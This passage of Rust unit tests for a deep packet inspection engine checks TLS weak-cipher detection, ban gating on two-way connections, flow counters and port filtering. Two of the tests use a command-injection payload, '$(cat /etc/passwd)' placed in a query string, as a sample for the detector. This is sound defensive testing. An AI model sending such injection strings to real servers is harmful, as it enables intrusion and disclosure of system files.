        assert!(
            matches.iter().any(|m| m.rule_name == "exfil-test"),
            "custom text pattern must still match via byte regex: {:?}",
            matches.iter().map(|m| &m.rule_name).collect::<Vec<_>>()
        );
        assert_eq!(matches[0].matched_data, "EXFILTEST-12345");
    }

    #[test]
    fn test_tls_rules_only_in_client_hello() {
        let config = DpiConfig {
            enabled: true,
            detect_sqli: false,
            detect_xss: false,
            detect_cmdi: false,
            detect_path_traversal: false,
            detect_shellcode: false,
            detect_protocol_anomaly: true,
            ..Default::default()
        };
        let engine = DpiEngine::new(config).unwrap();

        // Plain HTTP with stray NUL bytes is not TLS: cipher rules must not run
        let mut http = b"POST /upload HTTP/1.1\r\nHost: x\r\n\r\n".to_vec();
        http.extend_from_slice(&[0x00, 0x00]);
        http.extend_from_slice(&[b'A'; 200]);
        let matches = engine.inspect_payload(&http);
        assert!(
            matches.iter().all(|m| !m.rule_name.starts_with("tls_")),
            "TLS rules fired on non-TLS payload: {:?}",
            matches.iter().map(|m| &m.rule_name).collect::<Vec<_>>()
        );

        // A ClientHello offering the NULL cipher (0x0000) must still be
        // caught, and so must a cipher whose ID has a byte >= 0x80
        // (0xC011, ECDHE-RSA-RC4-SHA): those bytes never survive
        // from_utf8_lossy, so only a byte regex can see them.
        let mut body = vec![0x03, 0x03]; // client_version
        body.extend_from_slice(&[0u8; 32]); // random
        body.push(0); // session_id length
        body.extend_from_slice(&[0x00, 0x06]); // cipher_suites length
        body.extend_from_slice(&[0x00, 0x00, 0xc0, 0x11, 0x00, 0x2f]); // NULL + RC4 + AES128-SHA
        body.push(1); // compression methods length
        body.push(0); // null compression
        let mut hs = vec![0x01, 0x00, 0x00, body.len() as u8];
        hs.extend_from_slice(&body);
        let mut rec = vec![0x16, 0x03, 0x01, 0x00, hs.len() as u8];
        rec.extend_from_slice(&hs);

        let matches = engine.inspect_payload(&rec);
        assert!(
            matches.iter().any(|m| m.rule_name == "tls_null_cipher"),
            "NULL cipher in ClientHello should be detected: {:?}",
            matches.iter().map(|m| &m.rule_name).collect::<Vec<_>>()
        );
        assert!(
            matches.iter().any(|m| m.rule_name == "tls_rc4_cipher"),
            "high-byte RC4 cipher ID should be detected: {:?}",
            matches.iter().map(|m| &m.rule_name).collect::<Vec<_>>()
        );
    }

    /// Ban gate (audit 4.1): a detection on a one-way conversation reports
    /// two_way=false (drop only, no ban); once the reverse direction has been
    /// seen, the same detection reports two_way=true and may ban.
    #[test]
    fn test_dpi_ban_requires_two_way_conn() {
        let make_engine = || {
            DpiEngine::new(DpiConfig {
                enabled: true,
                detect_cmdi: true,
                action: "ban".to_string(),
                packets_per_conn: 10,
                inspected_ports: vec![],
                excluded_ports: vec![],
                ..Default::default()
            })
            .unwrap()
        };
        let attack = {
            let payload = b"GET /?q=$(cat /etc/passwd) HTTP/1.1\r\nHost: x\r\n\r\n";
            let builder =
                etherparse::PacketBuilder::ipv4([198, 18, 66, 10], [198, 18, 77, 10], 64)
                    .tcp(43212, 80, 1, 64240);
            let mut pkt = Vec::with_capacity(builder.size(payload.len()));
            builder.write(&mut pkt, payload).unwrap();
            pkt
        };

        // One-way: only the attacker's direction was ever seen.
        let mut engine = make_engine();
        let (verdict, report) = engine.process_packet(&attack);
        assert!(matches!(verdict, Verdict::Drop), "packet must still drop");
        let (_, _, two_way) = report.expect("detection must still be reported");
        assert!(!two_way, "a one-way conversation must not be ban-eligible");

        // Two-way: the server answered first (through the same queue), so the
        // source demonstrably receives packets.
        let mut engine = make_engine();
        let reply = {
            let payload = b"HTTP/1.1 200 OK\r\n\r\n";
            let builder =
                etherparse::PacketBuilder::ipv4([198, 18, 77, 10], [198, 18, 66, 10], 64)
                    .tcp(80, 43212, 1, 64240);
            let mut pkt = Vec::with_capacity(builder.size(payload.len()));
            builder.write(&mut pkt, payload).unwrap();
            pkt
        };
        let (reply_verdict, reply_report) = engine.process_packet(&reply);
        assert!(matches!(reply_verdict, Verdict::Accept));
        assert!(reply_report.is_none());
        let (verdict, report) = engine.process_packet(&attack);
        assert!(matches!(verdict, Verdict::Drop));
        let (_, _, two_way) = report.expect("detection must be reported");
        assert!(two_way, "a two-way conversation is ban-eligible");

        // A reflected RST is not a conversation: a spoofed packet to a closed
        // port bounces one off the victim's server, and it must not make the
        // spoofed source ban-eligible.
        let mut engine = make_engine();
        let rst_reply = {
            let builder =
                etherparse::PacketBuilder::ipv4([198, 18, 77, 10], [198, 18, 66, 10], 64)
                    .tcp(80, 43212, 1, 64240)
                    .rst();
            let mut pkt = Vec::with_capacity(builder.size(1));
            builder.write(&mut pkt, &[0u8]).unwrap();
            pkt
        };
        engine.process_packet(&rst_reply);
        let (verdict, report) = engine.process_packet(&attack);
        assert!(matches!(verdict, Verdict::Drop));
        let (_, _, two_way) = report.expect("detection must be reported");
        assert!(!two_way, "an RST reply must not grant two-way status");
    }

    #[test]
    fn test_long_flow_survives_256_packets() {
        // Regression: packets_seen was a u8. Packet 256 of a connection
        // wrapped it — a silent re-inspection cycle before release had
        // overflow-checks, a per-packet panic (and with containment, a dead
        // flow) after. Debug builds carry overflow checks, so this test
        // panicked before the fix.
        let config = DpiConfig {
            enabled: true,
            packets_per_conn: 10,
            inspected_ports: vec![],
            excluded_ports: vec![],
            ..Default::default()
        };
        let mut engine = DpiEngine::new(config).unwrap();

        let payload = b"0123456789abcdef";
        let builder = etherparse::PacketBuilder::ipv4([198, 18, 66, 10], [198, 18, 77, 10], 64)
            .tcp(43211, 80, 1, 64240);
        let mut pkt = Vec::with_capacity(builder.size(payload.len()));
        builder.write(&mut pkt, payload).unwrap();

        for i in 0..300u32 {
            let (verdict, threat) = engine.process_packet(&pkt);
            assert!(
                matches!(verdict, Verdict::Accept),
                "clean packet {i} of a long flow must be accepted"
            );
            assert!(threat.is_none());
        }
    }

    #[test]
    fn test_one_report_per_flow() {
        // Regression: every packet of a bad flow re-matched and emitted its
        // own ban event (5-11 duplicate bans per IP in the lab).
        let config = DpiConfig {
            enabled: true,
            detect_cmdi: true,
            action: "ban".to_string(),
            packets_per_conn: 10,
            inspected_ports: vec![],
            excluded_ports: vec![],
            ..Default::default()
        };
        let mut engine = DpiEngine::new(config).unwrap();

        let payload = b"GET /?q=$(cat /etc/passwd) HTTP/1.1\r\nHost: x\r\n\r\n";
        let builder = etherparse::PacketBuilder::ipv4([198, 18, 66, 10], [198, 18, 77, 10], 64)
            .tcp(43210, 80, 1, 64240);
        let mut pkt = Vec::with_capacity(builder.size(payload.len()));
        builder.write(&mut pkt, payload).unwrap();

        let (v1, t1) = engine.process_packet(&pkt);
        assert!(matches!(v1, Verdict::Drop), "threat packet must be dropped");
        assert!(t1.is_some(), "first packet must report the threat");

        let (v2, t2) = engine.process_packet(&pkt);
        assert!(matches!(v2, Verdict::Drop), "repeat packet must still be dropped");
        assert!(t2.is_none(), "same flow must not report a second time");
    }

    #[test]
    fn test_port_filtering() {
        let mut config = DpiConfig::default();
        config.excluded_ports = vec![443, 22];
        config.inspected_ports = vec![];

        let engine = DpiEngine::new(config).unwrap();

        assert!(!engine.should_inspect_port(443));
        assert!(!engine.should_inspect_port(22));
        assert!(engine.should_inspect_port(80));
        assert!(engine.should_inspect_port(8080));
    }
}
